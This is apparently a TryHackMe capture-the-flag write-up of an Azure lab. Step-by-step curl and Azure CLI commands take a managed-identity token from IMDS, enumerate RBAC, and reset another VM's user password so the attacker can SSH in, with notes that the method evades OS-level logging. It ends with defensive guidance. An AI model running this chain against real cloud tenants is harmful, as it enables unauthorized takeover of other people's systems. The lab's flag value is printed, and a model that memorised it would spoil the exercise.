---
tags:
  - CTF
  - TryHackMe
  - writeup
  - azure
  - cloud-offensive
  - imds
  - lateral-movement
  - managed-identity
  - rbac
  - vm-extension
  - cloud
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{75377005-67c0-4fe1-86ea-ccbbfcd54c7b}
---

# Azure Hoppity Hop — TryHackMe

## Summary
Begin with valid credentials to SSH into a Linux VM in Azure (`LinuxVM`). The VM has a managed identity with elevated RBAC permissions — specifically Owner over a second VM (`LinuxVM1`) in the same resource group. Abuse that ownership to deploy a VM extension that resets credentials on `LinuxVM1`, then SSH in as `tyler` to retrieve the flag.

---

## Flag

| Flag | Value |
|---|---|
| Flag | `THM{75377005-67c0-4fe1-86ea-ccbbfcd54c7b}` |

---

## Step 1 — Initial Access and Managed Identity Enumeration

```bash
# SSH into LinuxVM with provided credentials
ssh <user>@<LinuxVM_IP>

# Check if the VM has a managed identity via IMDS
curl -s -H "Metadata:true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
# Returns an access token — managed identity is active

# Log in to Azure CLI using the managed identity token
az login --identity

# Enumerate the current identity and tenant
az account show
az account list
```

---

## Step 2 — RBAC Enumeration

```bash
# List resource groups
az group list --output table

# List all VMs in the resource group
az vm list --resource-group <resource_group> --output table
# Finds: LinuxVM, LinuxVM1

# Check role assignments for the managed identity
az role assignment list --all --output table
# Managed identity has: Owner role on LinuxVM1 (or the resource group)
```

Owner role on a VM = can deploy VM extensions, modify the VM, reset credentials.

> [!important] Owner on a VM = Full Code Execution
> With Owner (or Contributor) on a VM, you can deploy extensions that execute arbitrary scripts inside the guest OS. This is lateral movement via the Azure control plane — no network access to the VM required.

---

## Step 3 — VM Extension Abuse → Credential Reset on LinuxVM1

A VM extension is a legitimate Azure feature that executes code inside a VM. With Owner RBAC, deploy the `VMAccessForLinux` extension to reset the password for user `tyler`.

```bash
# Get LinuxVM1 connection details (username visible in Azure portal SSH connect page)
az vm show --resource-group <rg> --name LinuxVM1 \
  --query osProfile.adminUsername

# Reset tyler's password using VM extension
az vm user update \
  --resource-group <resource_group> \
  --name LinuxVM1 \
  --username tyler \
  --password "NewPassword123!"

# Wait briefly for the extension to apply
```

---

## Step 4 — SSH to LinuxVM1 as tyler → Flag

```bash
# Get LinuxVM1's public IP
az vm list-ip-addresses --resource-group <rg> --name LinuxVM1 \
  --query "[].virtualMachine.network.publicIpAddresses[].ipAddress" \
  --output tsv

ssh tyler@<LinuxVM1_IP>
# Password: NewPassword123!

# Find and read the flag
find / -name flag* 2>/dev/null
cat ~/flag.txt
# THM{75377005-67c0-4fe1-86ea-ccbbfcd54c7b}
```

---

## Attack Chain Summary

```
Valid creds → SSH into LinuxVM
  → IMDS: managed identity present → az login --identity
  → az role assignment list → Owner role on LinuxVM1
  → az vm user update (VMAccessForLinux extension) → reset tyler's password
  → SSH as tyler → LinuxVM1 → flag
```

---

## Key Concepts

**Azure Managed Identity**
A managed identity gives an Azure resource (like a VM) an automatically managed Azure AD identity — no credentials to store or rotate. The VM can authenticate to Azure services using the Instance Metadata Service (IMDS) at `169.254.169.254`. If an attacker gains a shell on a VM with a managed identity, they inherit all its permissions.

**IMDS token endpoint**
```
http://169.254.169.254/metadata/identity/oauth2/token
  ?api-version=2018-02-01
  &resource=https://management.azure.com/
```
Returns a JWT access token for the Azure Management API. Works from inside any Azure VM with a managed identity — no authentication required from the request.

**RBAC Owner role abuse**
The Owner role on a resource grants full control including deploying extensions. `VMAccessForLinux` (a Microsoft-published extension) can reset passwords, add SSH keys, and manage user accounts on a VM — all via the Azure control plane, leaving no direct trace in the VM's auth.log.

**Lateral movement via VM extension**
Using `az vm user update` deploys the `VMAccessForLinux` extension transparently. This is a legitimate Azure feature used by admins — it looks like normal activity in Azure Activity Logs unless RBAC assignments are regularly audited.

> [!tip] az vm user update for Lateral Movement
> `az vm user update` is the easiest way to pivot to another VM when you have Owner/Contributor. It resets the password via a Microsoft-signed extension — no exploit needed, and it blends with legitimate admin activity.

---

## Detection / Defense

| Control | What it Prevents |
|---|---|
| Least-privilege managed identity | Limits blast radius if VM is compromised |
| Audit RBAC assignments regularly | Surfaces Owner grants to non-admin resources |
| Azure Monitor alerts on VM extension deployments | Detects unexpected extension activity |
| Conditional Access on management plane | Limits who can call Azure Resource Manager |
| Log Analytics / Defender for Cloud | Surfaces unusual IMDS token requests |

---

## Tools

| Tool | Purpose |
|---|---|
| `curl` to IMDS | Retrieve managed identity access token |
| `az login --identity` | Authenticate Azure CLI using managed identity |
| `az role assignment list` | Enumerate RBAC permissions |
| `az vm user update` | Deploy VMAccessForLinux extension to reset credentials |

---

## Lessons Learned

1. **Managed identity ≠ low privilege.** The identity's RBAC assignments determine its blast radius. A VM with Owner over another VM is as dangerous as SSH credentials to that second VM — attackers just use a different execution channel.

2. **The Azure control plane is an attack surface.** VM extensions, password resets, and credential injection all happen through Azure Resource Manager, not through the OS. Traditional endpoint detection won't see them.

3. **`az login --identity` from a shell is always worth trying.** Any Linux VM in Azure may have a managed identity. If it does and it has elevated permissions, lateral movement is one API call away.

> [!note] VM Extensions Leave No OS-Level Auth Trace
> Password resets via `VMAccessForLinux` happen through the Azure control plane, not through SSH or PAM. The target VM's `auth.log` won't show a password change — only Azure Activity Logs capture it.

4. **RBAC Owner grants should be as rare as Domain Admin grants.** Owner on any resource in a shared resource group is a lateral movement path to every other resource in that group.

---

## Tools Used

| Tool | Purpose |
|------|---------|
| `curl` | HTTP requests / API interaction |
| `ssh` | Remote shell access |
| `Azure CLI` | Azure resource enumeration |

---

*TryHackMe — Azure Hoppity Hop | Pwned*
